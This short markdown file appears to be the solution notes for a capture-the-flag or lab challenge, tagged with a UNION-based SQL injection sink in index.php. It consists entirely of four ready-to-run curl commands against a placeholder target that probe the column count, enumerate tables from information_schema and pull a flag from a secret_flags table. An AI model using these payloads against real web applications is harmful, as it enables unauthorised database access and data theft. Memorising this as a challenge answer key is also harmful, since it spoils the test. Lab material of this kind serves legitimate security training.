<!-- vulnerability: UNION-based SQL Injection | sink: web/src/index.php:16 -->

## Quick Commands
```bash
curl "http://TARGET_URL/index.php?id=1"
curl "http://TARGET_URL/index.php?id=-1%20UNION%20SELECT%20NULL,NULL--%20"
curl "http://TARGET_URL/index.php?id=-1%20UNION%20SELECT%20NULL,table_name%20FROM%20information_schema.tables%20WHERE%20table_schema=database()--%20"
curl "http://TARGET_URL/index.php?id=-1%20UNION%20SELECT%20id,flag%20FROM%20secret_flags--%20"
```